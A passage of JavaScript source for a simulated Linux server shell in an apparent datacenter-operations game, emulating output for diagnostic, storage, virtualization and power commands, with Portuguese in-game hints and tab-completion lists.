        case 'ifconfig': return env.lines(["Command 'ifconfig' not found, but can be installed with:", '', 'apt install net-tools', '', '(dica: use "ip a")']);
        case 'ethtool': return cmdEthtool(env, argv);
        case 'lspci': {
          const gi = gpuInfo(env);
          const gl = gi ? gi.list.map((x) => x.bus + ':00.0 ' + GPU_PCI[gi.gpu].replace(/\(rev a1\)$/, x.inc ? '(rev ff)' : '(rev a1)')) : [];
          return env.lines(gl.concat(['65:00.0 RAID bus controller: Broadcom / LSI MegaRAID 12GSAS/PCIe Secure SAS39xx (' + CONTROLLER[dev.model] + ')']).concat(dataIfaces(dev).map((i) => nicInfo(dev, i).pci.slice(5) + ' Ethernet controller: ' + nicInfo(dev, i).chip)));
        }
        case 'nvidia-smi': return cmdNvidiaSmi(env, argv);
        case 'rocm-smi': case 'amd-smi': return cmdRocmSmi(env, argv);
        case 'ping': {
          const host = argv.slice(1).find((a, i, arr) => !a.startsWith('-') && !(i > 0 && arr[i - 1] === '-c'));
          if (!host) return env.err('ping: usage error: Destination address required');
          const ci = argv.indexOf('-c');
          const r = T.resolve(state, host);
          if (r && r.target === 'host' && r.dev && r.dev.id === dev.id) return T.ping(env, host, { count: ci > 0 ? +argv[ci + 1] : 4 });
          if (!state.devices.some((d) => d.id === dev.id) || !T.hostUp(state, env.snap, dev)) {
            env.out('PING ' + host + ' 56(84) bytes of data.');
            return env.err('ping: sendmsg: Network is unreachable');
          }
          return T.ping(env, host, { count: ci > 0 ? +argv[ci + 1] : 4, src: T.primaryIp(state, dev) });
        }
        case 'traceroute': case 'mtr': return argv[1] ? T.traceroute(env, argv[argv.length - 1]) : env.err('Usage: traceroute host');
        case 'ssh': {
          const a = argv.slice(1).find((x) => !x.startsWith('-'));
          if (!a) return env.err('usage: ssh destination');
          if (!T.hostUp(state, env.snap, dev)) return env.err('ssh: connect to host ' + a + ' port 22: Network is unreachable');
          const r = T.resolve(state, a);
          if (!r) return env.err('ssh: Could not resolve hostname ' + a + ': Temporary failure in name resolution');
          return T.connect(env, r);
        }
        case 'sensors': return cmdSensors(env);
        case 'ipmitool': return cmdIpmitool(env, argv);
        case 'dmesg': return env.lines(dmesgLines(state, dev, argv.includes('-T')));
        case 'journalctl': return cmdJournalctl(env, argv);
        case 'smartctl': return cmdSmartctl(env, argv);
        case 'storcli': case 'storcli64': case 'perccli': case 'perccli64': {
          const vendor = EQ[dev.model].vendor;
          if (cmd.startsWith('perccli') && vendor !== 'Dell') return env.err(cmd + ': command not found (este servidor usa storcli64)');
          return cmdStorcli(env, argv);
        }
        case 'virsh': return cmdVirsh(env, argv);
        case 'ceph': return T.cluster.ceph(env, argv);
        case 'pcs': case 'crm_mon': return T.cluster.pcs(env, argv);
        case 'systemctl': return cmdSystemctl(env, argv);
        case 'top': case 'htop': return cmdTop(env);
        case 'rm': {
          const t = argv.filter((a) => !a.startsWith('-')).slice(1);
          if (!t.length) return env.err('rm: missing operand');
          if (t.some((p) => p.startsWith('/var/log/journal'))) {
            if (!argv.some((a) => /^-[a-z]*r/.test(a)) && t.some((p) => p.replace(/\/$/, '') === '/var/log/journal')) return env.err("rm: cannot remove '/var/log/journal': Is a directory");
            DCT.sim.incidents.freeDisk(state, dev.id);
            dev._vacuumed = state.time.hour;
            return env.dim('(funciona, mas o jeito limpo é "journalctl --vacuum-size=500M"; reinicie o journald: systemctl restart systemd-journald)');
          }
          if (t.some((p) => p.startsWith('/var/lib/libvirt/images'))) return env.err("rm: cannot remove '" + t[0] + "': Device or resource busy (disco de VM em uso)");
          return env.err("rm: cannot remove '" + t[0] + "': Operation not permitted");
        }
        case 'reboot': case 'shutdown': case 'poweroff': case 'halt': {
          const off = cmd === 'poweroff' || cmd === 'halt' || (cmd === 'shutdown' && !argv.includes('-r'));
          const run = (e2) => {
            DCT.sim.dcim.serverPower(e2.state, dev.id, off ? 'off' : 'cycle');
            e2.out('');
            e2.out('Broadcast message from root@' + T.hostName(dev) + ' on pts/0 (' + T.linuxDate(e2.now()).replace(' -03', '') + '):');
            e2.out('');
            e2.out('The system will ' + (off ? 'power off' : 'reboot') + ' now!');
            e2.out('');
            if (e2.ctx.console) {
              e2.pop();
              e2.dim(off ? '(servidor desligado; use power on no BMC para ligar)' : '(console: o servidor está reiniciando; volta em ~1 hora de jogo)');
            } else {
              e2.pop();
              e2.out('Connection to ' + T.hostName(dev) + ' closed by remote host.', 'dim');
              e2.out('Connection to ' + T.hostName(dev) + ' closed.', 'dim');
            }
          };
          return confirmHost(env, off ? 'power off' : 'reboot', run);
        }
        case 'exit': case 'logout': {
          env.out('logout');
          const wasConsole = env.ctx.console;
          env.pop();
          if (!wasConsole) env.dim('Connection to ' + T.hostName(dev) + ' closed.');
          return;
        }
        case 'sudo': return T.shells.linux.exec(env, argv.slice(1));
        case 'apt': case 'apt-get': return cmdApt(env, argv);
        case 'ps': return cmdPs(env);
        case 'kill': case 'pkill': case 'killall': return cmdKill(env, argv);
        case 'crontab': return cmdCrontab(env, argv);
        default:
          return env.err(cmd + ': command not found');
      }
    },
    complete(env, parts) {
      const { state, dev } = env;
      useDistro(dev);
      if (parts.length <= 1) return CMDS;
      const c0 = parts[0];
      if (c0 === 'virsh') {
        if (parts.length === 2) return ['list', 'dominfo', 'start', 'shutdown', 'destroy', 'reset', 'suspend', 'resume', 'console', 'migrate', 'domjobinfo'];
        const names = vms().ofHost(state, dev.id).map((c) => vms().name(state, c));
        if (parts[1] === 'migrate') {
          const peers = (DCT.sim.virt.clusterOf(state, dev.id) || { hosts: [] }).hosts.filter((id) => id !== dev.id).map((id) => 'qemu+ssh://' + T.hostName(DCT.sim.infra.deviceById(state, id)) + '/system');
          return ['--live', '--copy-storage-all', '--persistent', '--undefinesource', '--verbose'].concat(names, peers);
        }
        return names.concat(parts[1] === 'list' ? ['--all'] : []);
      }
      if (c0 === 'ceph') return parts.length === 2 ? ['-s', 'status', 'health', 'osd', 'df'] : ['detail', 'tree', 'stat'];
      if (c0 === 'pcs') {
        if (parts.length === 2) return ['status', 'node', 'stonith'];
        if (parts.length === 3) return ['standby', 'unstandby'];
        return ((DCT.sim.virt.clusterOf(state, dev.id) || { hosts: [] }).hosts).map((id) => T.hostName(DCT.sim.infra.deviceById(state, id)));
      }
      if (c0 === 'ethtool' || (c0 === 'ip' && parts.length > 3)) return dataIfaces(dev).map((i) => i.name);
      if (c0 === 'ip') return ['address', 'link', 'route', 'neigh', '-br'];
      if (['ssh', 'ping', 'traceroute'].includes(c0)) return T.hostWords(state, true);
      if (c0 === 'journalctl') return ['--disk-usage', '--vacuum-size=500M', '--vacuum-time=2d', '-p', 'err', '-k', '-xe', '-u', 'libvirtd'];
      if (c0 === 'storcli64' || c0 === 'perccli64' || c0 === 'storcli' || c0 === 'perccli') return ['/c0', 'show', '/c0/vall', '/c0/eall/sall', 'rebuild'];
      if (c0 === 'smartctl') return ['-a', '--scan', '-d', 'megaraid,0', 'megaraid,1', 'megaraid,2', 'megaraid,3', '/dev/sda'];
      if (c0 === 'ipmitool') return ['sdr', 'sel', 'list', 'chassis', 'status', 'lan', 'print'];
      if (c0 === 'cat' || c0 === 'du' || c0 === 'ls' || c0 === 'rm') return ['/etc/os-release', '/var/log/', '/var/log/journal/', '/var/log/*', '/var/lib/libvirt/images/', '/proc/meminfo', '/proc/cpuinfo'];
      if (c0 === 'apt') return ['update', 'list', '--upgradable', 'upgrade', 'install', '--only-upgrade', 'openssh-server', 'linux-image-generic', 'libvirt-daemon-system'];
      if (c0 === 'crontab') return ['-l', '-r'];
      if (c0 === 'systemctl') return parts.length === 2 ? ['status', 'restart'] : ['libvirtd', 'ssh', 'systemd-journald'];
      return [];
    },
  };

  T.linux = {
    useDistro, distroOf: (dev) => useDistro(dev).pretty, cur: () => CUR, DISTROS, diskSlots, DRIVE_MODEL, CONTROLLER, RAID_TYPE, diskUsage, cpuTemp, journalLines, dmesgLines, KERNEL, DISTRO, nicInfo,
    layout, uuid, cpuName, memUse, load, ifView, dataIfaces, vmTaps, miner, gpuInfo, GPU_SMI, raidTool, evLines, logEvents,
    cmds: { cat: cmdCat, df: cmdDf, du: cmdDu, free: cmdFree, apt: cmdApt, dnf: cmdDnf, kill: cmdKill, crontab: cmdCrontab, top: cmdTop, systemctl: cmdSystemctl, journalctl: cmdJournalctl, virsh: cmdVirsh },
  };
})();
